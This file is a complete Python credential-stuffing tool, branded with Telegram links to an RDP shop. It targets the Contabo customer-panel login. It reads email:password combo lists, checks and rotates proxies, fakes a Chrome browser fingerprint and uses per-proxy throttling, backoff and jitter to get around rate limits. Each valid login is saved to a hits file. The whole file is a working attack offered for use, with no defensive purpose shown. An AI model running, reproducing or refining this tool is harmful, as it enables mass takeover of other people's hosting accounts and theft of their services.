import sys, os, re, time, json, random, threading
from queue import Queue, Empty
from concurrent.futures import ThreadPoolExecutor

try:
    from curl_cffi import requests as cffi
except ImportError:
    print("pip install curl_cffi beautifulsoup4")
    sys.exit(1)

try:
    from bs4 import BeautifulSoup
except ImportError:
    print("pip install curl_cffi beautifulsoup4")
    sys.exit(1)

AUTH_BASE    = "https://auth.contabo.com/auth/realms/contabo"
CLIENT_ID    = "customer-panel"
REDIRECT     = "https://my.contabo.com/"
OUT_TXT_DEF  = "contabo_hits.txt"

CHANNEL      = "https://t.me/profrdpshop"
AUTHOR       = "https://t.me/Professorzal"

PROXY_TEST_TIMEOUT = 12
PROXY_TEST_THREADS = 40
PROXY_LIVE_SUFFIX  = "_live.txt"

PER_PROXY_MAX_USES  = 5
PER_PROXY_WINDOW    = 60
RATE_LIMIT_COOLDOWN = 180
RL_BACKOFF_BASE     = 20
RL_BACKOFF_MAX      = 240
RL_MAX_RETRIES      = 4
JITTER_MIN          = 1.0
JITTER_MAX          = 3.0
CHECK_THREADS       = 5

UA = ("Mozilla/5.0 (Windows NT 10.0; Win64; x64) "
      "AppleWebKit/537.36 (KHTML, like Gecko) "
      "Chrome/158.0.0.0 Safari/537.36")

class C:
    R="\033[0m"; B="\033[1m"; D="\033[90m"; W="\033[97m"
    RE="\033[91m"; GR="\033[92m"; YE="\033[93m"

def tty():
    try: return sys.stdout.isatty()
    except Exception: return False

USE_COLOR = tty()
def col(code, s): return (code + s + C.R) if USE_COLOR else s
def clear_line():
    if USE_COLOR: sys.stdout.write("\r\033[K")
    else: sys.stdout.write("\r")

def bar(cur, total, width=22):
    if total <= 0: return "[" + (" " * width) + "]"
    filled = int(width * cur / total)
    filled = max(0, min(width, filled))
    return "[%s%s]" % ("█" * filled, "░" * (width - filled))

hits_lock    = threading.Lock()
counter_lock = threading.Lock()
print_lock   = threading.Lock()
proxy_lock   = threading.Lock()

counters = {"checked":0,"hits":0,"fails":0,"errors":0,"rl":0}
hits_file     = None
proxy_state   = {}
proxy_penalty = {}
hits_records  = []
hits_meta     = {"proxies":0,"total":0}

def normalize_proxy(raw):
    raw = raw.strip()
    if not raw or raw.startswith("#"): return None
    if re.match(r'^(https?|socks5h?|socks4a?)://', raw): return raw
    m = re.match(r'^(?P<h>[^:/@]+):(?P<p>\d+):(?P<u>[^:@]+):(?P<w>.+)$', raw)
    if m: return "http://%s:%s@%s:%s" % (m.group("u"),m.group("w"),m.group("h"),m.group("p"))
    m = re.match(r'^(?P<h>[^:/@]+):(?P<p>\d+)$', raw)
    if m: return "http://%s:%s" % (m.group("h"),m.group("p"))
    if "@" in raw and "://" not in raw: return "http://" + raw
    return None

def load_proxies(path):
    out = []
    with open(path, "r", encoding="utf-8", errors="ignore") as f:
        for ln in f:
            p = normalize_proxy(ln)
            if p: out.append(p)
    return out

def test_proxy(proxy):
    proxies = {"http": proxy, "https": proxy}
    last_err = ""
    for url in ("https://api.ipify.org?format=json", "https://httpbin.org/ip"):
        t0 = time.time()
        try:
            r = cffi.get(url, proxies=proxies, impersonate="chrome136",
                         timeout=PROXY_TEST_TIMEOUT,
                         headers={"User-Agent": UA, "Accept": "application/json, */*"})
            dt = time.time() - t0
            if r.status_code != 200:
                last_err = "http %d" % r.status_code; continue
            try:
                j = r.json(); ip = j.get("ip","") or j.get("origin","")
            except Exception:
                ip = (r.text or "").strip()[:64]
            return {"proxy":proxy,"ok":True,"latency":round(dt,2),"ip":ip}
        except Exception as e:
            last_err = str(e)[:80]; continue
    return {"proxy":proxy,"ok":False,"err":last_err}

def run_proxy_test(plist, threads=PROXY_TEST_THREADS):
    if not plist: return []
    total = len(plist)
    print(); print(col(C.W+C.B, "  proxy check"))
    print(col(C.D, "    %d proxies  ·  %d threads" % (total, threads))); print()
    q = Queue()
    for p in plist: q.put(p)
    live = []; dead = 0; done = 0; live_lock = threading.Lock()
    def worker():
        nonlocal dead, done
        while True:
            try: p = q.get(timeout=2)
            except Empty: return
            res = test_proxy(p)
            with live_lock:
                done += 1
                if res.get("ok"):
                    live.append(res)
                    sys.stdout.write("\r\033[K%s%-52s  %5.2fs  ip=%s\n"
                                     % (col(C.GR,"  ✓  "), p[:52], res["latency"], res.get("ip","")[:20]))
                else:
                    dead += 1
                    sys.stdout.write("\r\033[K%s%-52s  %s\n"
                                     % (col(C.RE,"  ✗  "), p[:52], res.get("err","")[:36]))
            with print_lock:
                clear_line()
                sys.stdout.write("     %s  done %d/%d  live %s  dead %s"
                                 % (col(C.W, bar(done,total)), done, total,
                                    col(C.GR, str(len(live))), col(C.RE, str(dead))))
                sys.stdout.flush()
    with ThreadPoolExecutor(max_workers=threads) as ex:
        futs = [ex.submit(worker) for _ in range(threads)]
        for f in futs: f.result()
    print(); print()
    live.sort(key=lambda r: r["latency"])
    return live

def proxy_ready(p):
    now = time.time()
    if proxy_penalty.get(p,0) > now: return False
    rec = proxy_state.get(p)
    if rec is None: return True
    start, count = rec
    if now - start > PER_PROXY_WINDOW: return True
    return count < PER_PROXY_MAX_USES

def consume_proxy(p):
    now = time.time()
    with proxy_lock:
        rec = proxy_state.get(p)
        if rec is None or now - rec[0] > PER_PROXY_WINDOW:
            proxy_state[p] = [now,1]
        else:
            proxy_state[p][1] += 1

def penalize_proxy(p, seconds=RATE_LIMIT_COOLDOWN):
    with proxy_lock:
        proxy_penalty[p] = time.time() + seconds

def pick_proxy(proxies, timeout=90):
    if not proxies: return None
    t0 = time.time()
    while time.time() - t0 < timeout:
        avail = [p for p in proxies if proxy_ready(p)]
        if avail:
            p = random.choice(avail); consume_proxy(p); return p
        time.sleep(0.5)
    best = min(proxies, key=lambda x: proxy_penalty.get(x,0))
    consume_proxy(best); return best

def _requeue_later(q, user, pw, attempts, delay):
    time.sleep(delay); q.put((user,pw,attempts+1))

def try_login(email, password, proxy=None):
    s = cffi.Session(impersonate="chrome136")
    if proxy: s.proxies = {"http":proxy,"https":proxy}

    try:
        r = s.get(AUTH_BASE + "/protocol/openid-connect/auth",
                  params={"client_id":CLIENT_ID,"redirect_uri":REDIRECT,
                          "response_type":"code","scope":"openid"},
                  timeout=25, allow_redirects=True,
                  headers={"User-Agent":UA,
                           "Accept":"text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
                           "Accept-Language":"en-GB,en;q=0.9,fa-IR;q=0.8,fa;q=0.7,en-US;q=0.6"})
        if r.status_code >= 400:
            return "ERROR", f"auth HTTP {r.status_code}", {}, {}, {}

        soup = BeautifulSoup(r.text, "html.parser")
        form = soup.find("form", {"id":"kc-form-login"})
        if not form:
            return "ERROR", "no login form", {}, {}, {}

        action = form.get("action","")
        m1 = re.search(r"session_code=([^&]+)", action)
        m2 = re.search(r"execution=([^&]+)", action)
        if not (m1 and m2):
            return "ERROR", "missing session_code/execution", {}, {}, {}

        r2 = s.post(action,
                    data={"username":email,"password":password,
                          "rememberMe":"on","credentialId":""},
                    timeout=25, allow_redirects=False,
                    headers={"User-Agent":UA,
                             "Content-Type":"application/x-www-form-urlencoded",
                             "Origin":"null","Referer":r.url,
                             "Accept":"text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
                             "Accept-Language":"en-GB,en;q=0.9,fa-IR;q=0.8,fa;q=0.7,en-US;q=0.6"})

        body = r2.text or ""
        low  = body.lower()

        if r2.status_code == 302:
            loc = r2.headers.get("Location","")
            if "code=" in loc and "my.contabo.com" in loc:
                return "HIT", "", {"redirect":loc}, {}, {}
            if "error" in loc.lower():
                return "FAIL", "", {}, {}, {}
            return "HIT", "", {"redirect":loc}, {}, {}

        if "invalid" in low or "incorrect" in low or "wrong" in low:
            return "FAIL", "", {}, {}, {}
        if "too many" in low or "rate limit" in low or "locked" in low:
            return "RATE_LIMIT", "", {}, {}, {}
        if "captcha" in low or "turnstile" in low:
            return "ERROR", "captcha required", {}, {}, {}

        return "FAIL", "", {}, {}, {}

    except Exception as e:
        err = str(e)[:120]
        return "ERROR", err, {}, {}, {}

def _write_hits_file(path):
    total = len(hits_records)
    ts_hdr = time.strftime("%Y-%m-%d %H:%M UTC", time.gmtime())
    W = 68; line = "=" * W
    header = [
        " Contabo Hits  ·  zal checker",
        " t.me/Professorzal  ·  t.me/profrdpshop",
        " generated %s" % ts_hdr,
        " %d hits  ·  %d checked  ·  %d proxies" % (
            total, counters["checked"], hits_meta.get("proxies",0)),
    ]
    with open(path, "w", encoding="utf-8") as f:
        f.write(line + "\n")
        for h in header: f.write(h.ljust(W) + "\n")
        f.write(line + "\n")
        for i, r in enumerate(hits_records, 1):
            f.write("\n")
            f.write(" [%d]  %s\n" % (i, r["ts"]))
            f.write("      %-8s : %s\n" % ("email", r["email"] or ""))
            f.write("      %-8s : %s\n" % ("pass",  r["pass"]  or ""))

def record_hit(path, email, password):
    rec = {
        "ts":    time.strftime("%Y-%m-%dT%H:%M:%SZ", time.gmtime()),
        "email": (email or "").replace("\n"," ").strip(),
        "pass":  (password or "").replace("\n"," ").strip(),
    }
    with hits_lock:
        hits_records.append(rec)
        _write_hits_file(path)

def render_hit_block(idx, email, password):
    W = 62
    top = col(C.GR, "  +-- HIT #%d " % idx) + col(C.GR, "-" * max(0, W-14-len(str(idx)))) + col(C.GR, "-+")
    bot = col(C.GR, "  +" + "-" * W + "+")
    out = [top,
           "  |  %-9s %s" % (col(C.B,"email:"), email),
           "  |  %-9s %s" % (col(C.B,"pass:"),  password),
           bot]
    return "\n".join(out)

def render_summary(data):
    W = 46
    plain = ["  |  %-14s : %s" % (k,v) for k,v in data]
    top = "  +-- summary " + "-" * (W-12) + "+"
    bot = "  +" + "-" * W + "+"
    return "\n".join([top] + plain + [bot])

def run_combo_check(combos, proxies, out_path, threads=CHECK_THREADS):
    global hits_file, hits_records
    hits_file = out_path; hits_records = []
    _write_hits_file(hits_file)

    total = len(combos)
    print(); print(col(C.W+C.B, "  combo check"))
    print(col(C.D, "    %d combos  ·  %d threads  ·  %d proxies" % (total, threads, len(proxies)))); print()

    q = Queue()
    for u,p in combos: q.put((u,p,0))
    t0 = time.time()
    stop_event = threading.Event()

    def draw_progress(c):
        with print_lock:
            clear_line()
            sys.stdout.write("     %s  checked %d/%d  ·  hits %s  ·  fails %s  ·  rl %s  ·  err %s"
                             % (col(C.W, bar(c,total)), c, total,
                                col(C.GR, str(counters["hits"])),
                                col(C.RE, str(counters["fails"])),
                                col(C.YE, str(counters["rl"])),
                                col(C.D,  str(counters["errors"]))))
            sys.stdout.flush()

    def worker():
        while not stop_event.is_set():
            try: item = q.get(timeout=3)
            except Empty: return
            email, password, attempts = item
            proxy = pick_proxy(proxies) if proxies else None
            status, note, captured, tokens, intel = try_login(email, password, proxy)

            with counter_lock:
                counters["checked"] += 1
                c = counters["checked"]

            if status == "HIT":
                with counter_lock: counters["hits"] += 1; hit_idx = counters["hits"]
                record_hit(hits_file, email, password)
                with print_lock:
                    clear_line(); sys.stdout.write("\n")
                    sys.stdout.write(render_hit_block(hit_idx, email, password) + "\n")
                    sys.stdout.flush()
            elif status == "RATE_LIMIT":
                with counter_lock: counters["rl"] += 1
                if proxy: penalize_proxy(proxy, RATE_LIMIT_COOLDOWN)
                if attempts < RL_MAX_RETRIES:
                    backoff = min(RL_BACKOFF_BASE * (2**attempts), RL_BACKOFF_MAX)
                    delay = backoff + random.uniform(0,5)
                    threading.Thread(target=lambda u=email,p=password,a=attempts,d=delay:
                                     _requeue_later(q,u,p,a,d), daemon=True).start()
            elif status == "FAIL":
                with counter_lock: counters["fails"] += 1
            else:
                with counter_lock: counters["errors"] += 1

            draw_progress(c)
            time.sleep(random.uniform(JITTER_MIN, JITTER_MAX))

    with ThreadPoolExecutor(max_workers=threads) as ex:
        futs = [ex.submit(worker) for _ in range(threads)]
        try:
            for f in futs: f.result()
        except KeyboardInterrupt:
            print("\n" + col(C.YE, "  [!] Ctrl+C"))
            stop_event.set()

    print(); print()
    dt = time.time() - t0
    print(col(C.W+C.B, "  done")); print()
    print(render_summary([
        ("elapsed", "%.1fs" % dt),
        ("checked", str(counters["checked"])),
        ("hits",    col(C.GR, str(counters["hits"]))),
        ("fails",   str(counters["fails"])),
        ("rl",      str(counters["rl"])),
        ("errors",  str(counters["errors"])),
        ("hits file", hits_file),
    ])); print()

def ask(prompt, default=None):
    suffix = (" [%s]" % default) if default else ""
    try: val = input(col(C.B,"  ? ") + prompt + col(C.D,suffix) + " : ").strip()
    except EOFError: return default
    if not val and default is not None: return default
    return val

def ask_int(prompt, default):
    v = ask(prompt, str(default))
    try: return int(v)
    except Exception: return default

def ask_yes(prompt, default="y"):
    v = ask(prompt + " (y/n)", default).lower()
    return v.startswith("y")

def main():
    print()
    print(col(C.W+C.B, "  zal contabo.com checker"))
    print(col(C.D, "  t.me/Professorzal  ·  t.me/profrdpshop"))
    print()

    use_proxies = ask_yes("Use proxies?", "y")
    live_proxies = []

    if use_proxies:
        pfile = ask("Proxy file path", "proxies.txt")
        if not os.path.exists(pfile):
            print(col(C.RE, "  [!] not found: %s" % pfile)); return 1
        raw = load_proxies(pfile)
        print(col(C.D, "  ·  loaded %d proxies" % len(raw)))
        threads_t = ask_int("Test threads", PROXY_TEST_THREADS)
        live_res = run_proxy_test(raw, threads=threads_t)
        live_proxies = [r["proxy"] for r in live_res]
        out_live = os.path.splitext(pfile)[0] + PROXY_LIVE_SUFFIX
        with open(out_live, "w", encoding="utf-8") as f:
            for p in live_proxies: f.write(p + "\n")
        if live_proxies:
            print(col(C.GR, "  live proxies: %d" % len(live_proxies)))
        else:
            print(col(C.RE, "  no live proxies — abort")); return 1

    cfile = ask("Combo file path", "combo.txt")
    if not os.path.exists(cfile):
        print(col(C.RE, "  [!] not found: %s" % cfile)); return 1

    combos = []
    with open(cfile, "r", encoding="utf-8", errors="ignore") as f:
        for ln in f:
            ln = ln.strip()
            if not ln or ln.startswith("#"): continue
            for sep in (":","|",";"):
                if sep in ln:
                    u,p = ln.split(sep,1)
                    combos.append((u.strip(),p.strip())); break
    if not combos:
        print(col(C.RE, "  [!] no combos")); return 1
    print(col(C.D, "  ·  loaded %d combos" % len(combos)))

    out_txt = ask("Output txt path", OUT_TXT_DEF)
    threads_c = ask_int("Check threads", CHECK_THREADS)
    hits_meta["proxies"] = len(live_proxies)
    hits_meta["total"]   = len(combos)
    run_combo_check(combos, live_proxies, out_txt, threads=threads_c)
    return 0

if __name__ == "__main__":
    try: sys.exit(main())
    except KeyboardInterrupt:
        print("\n" + col(C.YE, "  [!] aborted by user")); sys.exit(130)